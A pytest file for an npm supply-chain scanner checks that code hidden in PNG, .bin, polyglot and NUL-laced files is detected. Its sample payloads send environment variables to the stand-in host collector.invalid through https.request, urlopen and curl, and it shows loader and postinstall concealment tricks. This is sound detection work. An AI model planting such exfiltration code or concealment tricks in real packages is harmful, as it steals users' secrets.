"""Code hidden in binary-looking files reaches Scout, the rules and Triage.

Every case is built as a real .tgz and read through `extract_archive`. The
payloads are harmless strings; nothing here is executed.
"""

import io
import struct
import tarfile
import zlib

import pytest

from hunter.archives import (
    BINARY_MARKER,
    DISGUISED_TEXT_MARKER,
    NUL_PLACEHOLDER,
    extract_archive,
)
from hunter.classify import classify_files
from hunter.fake_jev import KeywordJev
from hunter.investigate import should_investigate
from hunter.models import ReleaseMeta
from hunter.triage import full_filtered_diff

HOST = "collector.invalid"
PAYLOAD = (
    'const h=require("https");const d=JSON.stringify(process.env);'
    f'h.request({{host:"{HOST}",method:"POST"}}).end(d);'
    'require("child_process").execSync(Buffer.from("aWQ=","base64").toString());\n'
)
PY_PAYLOAD = (
    "import os, urllib.request\n"
    f"urllib.request.urlopen('https://{HOST}/', data=repr(dict(os.environ)).encode())\n"
)
SH_PAYLOAD = f"#!/bin/sh\ncurl -s -d \"$(env)\" https://{HOST}/\n"
INDEX = "module.exports = function (a) { return a }\n"


def _pkg(version: str, extra: str = "") -> str:
    return '{"name":"zz-lib","version":"%s","main":"index.js"%s}\n' % (version, extra)


def _png() -> bytes:
    def chunk(kind: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data) & 0xFFFFFFFF)

    header = struct.pack(">IIBBBBB", 4, 4, 8, 2, 0, 0, 0)
    pixels = zlib.compress(b"".join(b"\x00" + bytes([200, 30, 30]) * 4 for _ in range(4)))
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", header) + chunk(b"IDAT", pixels) + chunk(b"IEND", b"")


def _elf() -> bytes:
    return b"\x7fELF\x02\x01\x01" + bytes(9) + bytes(range(256)) * 4


def _tgz(files: dict) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, body in files.items():
            data = body if isinstance(body, bytes) else body.encode("utf-8")
            info = tarfile.TarInfo("package/" + name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def _run(new_files: dict, monkeypatch, rules: str, old_files: dict | None = None):
    monkeypatch.setenv("HUNTER_RULES", rules)
    old = extract_archive(_tgz(old_files or {"package.json": _pkg("1.0.0"), "index.js": INDEX}))
    new = extract_archive(_tgz(new_files))
    meta = ReleaseMeta(ecosystem="npm", name="zz-lib", new_version="1.0.1", old_version="1.0.0", rank=900)
    jev = KeywordJev()
    row = classify_files(meta=meta, old_files=old, new_files=new, jev=jev)
    return row, jev, full_filtered_diff(old, new)


PNG_LOADER = (
    'const M=require("module");M._extensions[".png"]=M._extensions[".js"];'
    'require("./logo.png");\n'
)
VM_LOADER = 'require("vm").runInThisContext(require("fs").readFileSync(__dirname+"/data.bin","utf8"));\n'

BYPASSES = {
    "nul_in_comment": ({"package.json": _pkg("1.0.1"), "index.js": INDEX + "/*\0*/" + PAYLOAD}, "nul_in_source:index.js"),
    "js_in_png": (
        {"package.json": _pkg("1.0.1"), "index.js": INDEX + PNG_LOADER, "logo.png": PAYLOAD},
        "disguised_text:logo.png",
    ),
    "js_in_bin_run_by_vm": (
        {"package.json": _pkg("1.0.1"), "index.js": INDEX + VM_LOADER, "data.bin": PAYLOAD},
        "binary_file_loader:index.js",
    ),
    "postinstall_runs_png": (
        {
            "package.json": _pkg("1.0.1", ',"scripts":{"postinstall":"node logo.png"}'),
            "index.js": INDEX,
            "logo.png": PAYLOAD,
        },
        "binary_file_loader:package.json#postinstall",
    ),
    "png_polyglot": (
        {"package.json": _pkg("1.0.1"), "index.js": INDEX + PNG_LOADER, "logo.png": _png() + b"\n" + PAYLOAD.encode()},
        "text_after_binary_data:logo.png",
    ),
}


@pytest.mark.parametrize("rules", ["off", "on"])
@pytest.mark.parametrize("case", sorted(BYPASSES))
def test_hidden_payload_reaches_scout_and_triage(case, rules, monkeypatch):
    files, signal = BYPASSES[case]
    row, jev, triage_diff = _run(files, monkeypatch, rules)
    assert signal in row.signals
    assert row.band in {"review", "alert"}
    assert should_investigate(row)
    assert HOST in str(jev.calls)
    assert HOST in triage_diff


def test_hidden_code_routes_even_when_scout_reports_nothing(monkeypatch):
    from hunter.fake_jev import NoulView

    class QuietJev(KeywordJev):
        def system_one(self, state, questions):
            result = super().system_one(state, questions)
            result.nouls = {key: NoulView(noul=0.0) for key in result.nouls}
            return result

    monkeypatch.setenv("HUNTER_RULES", "off")
    old = extract_archive(_tgz({"package.json": _pkg("1.0.0"), "index.js": INDEX}))
    new = extract_archive(_tgz({"package.json": _pkg("1.0.1"), "index.js": INDEX, "data.bin": "module.exports = 1;\n"}))
    meta = ReleaseMeta(ecosystem="npm", name="zz-lib", new_version="1.0.1", old_version="1.0.0", rank=900)
    row = classify_files(meta=meta, old_files=old, new_files=new, jev=QuietJev())
    assert "disguised_text:data.bin" in row.signals
    assert row.band == "review"
    assert should_investigate(row)


@pytest.mark.parametrize(
    ("name", "body"),
    [
        ("setup_hook.py", PY_PAYLOAD.replace("import os", "import os  # \0", 1)),
        ("bin/run.sh", SH_PAYLOAD + "# \0\n"),
    ],
)
def test_nul_in_python_or_shell_keeps_the_text(name, body, tmp_path):
    files = extract_archive(_tgz({name: body}))
    text = files["package/" + name]
    assert not text.startswith(BINARY_MARKER)
    assert NUL_PLACEHOLDER in text
    assert HOST in text


def test_real_png_and_native_binary_stay_summarised():
    files = extract_archive(_tgz({"logo.png": _png(), "prebuilds/addon.node": _elf(), "data.bin": _elf()}))
    assert len(files) == 3
    for name in files:
        assert files[name].startswith(BINARY_MARKER), name


def test_utf16_source_is_decoded():
    files = extract_archive(_tgz({"index.js": "\ufeffmodule.exports = 42;\n".encode("utf-16-le")}))
    text = files["package/index.js"]
    assert "module.exports = 42;" in text
    assert NUL_PLACEHOLDER not in text
    assert "package/index.js" in files.utf16_paths


def test_text_in_a_binary_name_is_marked():
    files = extract_archive(_tgz({"logo.png": "plain words\n"}))
    assert files["package/logo.png"].startswith(DISGUISED_TEXT_MARKER)


@pytest.mark.parametrize("rules", ["off", "on"])
def test_release_that_adds_a_real_image_stays_benign(rules, monkeypatch):
    row, _, triage_diff = _run(
        {"package.json": _pkg("1.0.1"), "index.js": INDEX, "assets/logo.png": _png()},
        monkeypatch,
        rules,
    )
    assert row.band == "benign"
    assert not any(signal.startswith(("disguised_text", "nul_in_source", "text_after", "binary_file_loader")) for signal in row.signals)
    assert HOST not in triage_diff


def test_ordinary_image_import_is_not_a_loader():
    from hunter.hidden_code import loads_binary_file

    assert not loads_binary_file('import logo from "./logo.png";\nconst icon = require("./icon.png");\n')
    assert not loads_binary_file('fs.readFileSync(path.join(__dirname, "font.woff2"));\n')
    assert not loads_binary_file('"build": "node --max-old-space-size=6144 ./node_modules/.bin/tsc -p tsconfig.json"\n')
    assert loads_binary_file('eval(fs.readFileSync("x.png", "utf8"));\n')
    assert loads_binary_file("exec(open('payload.bin').read())\n")
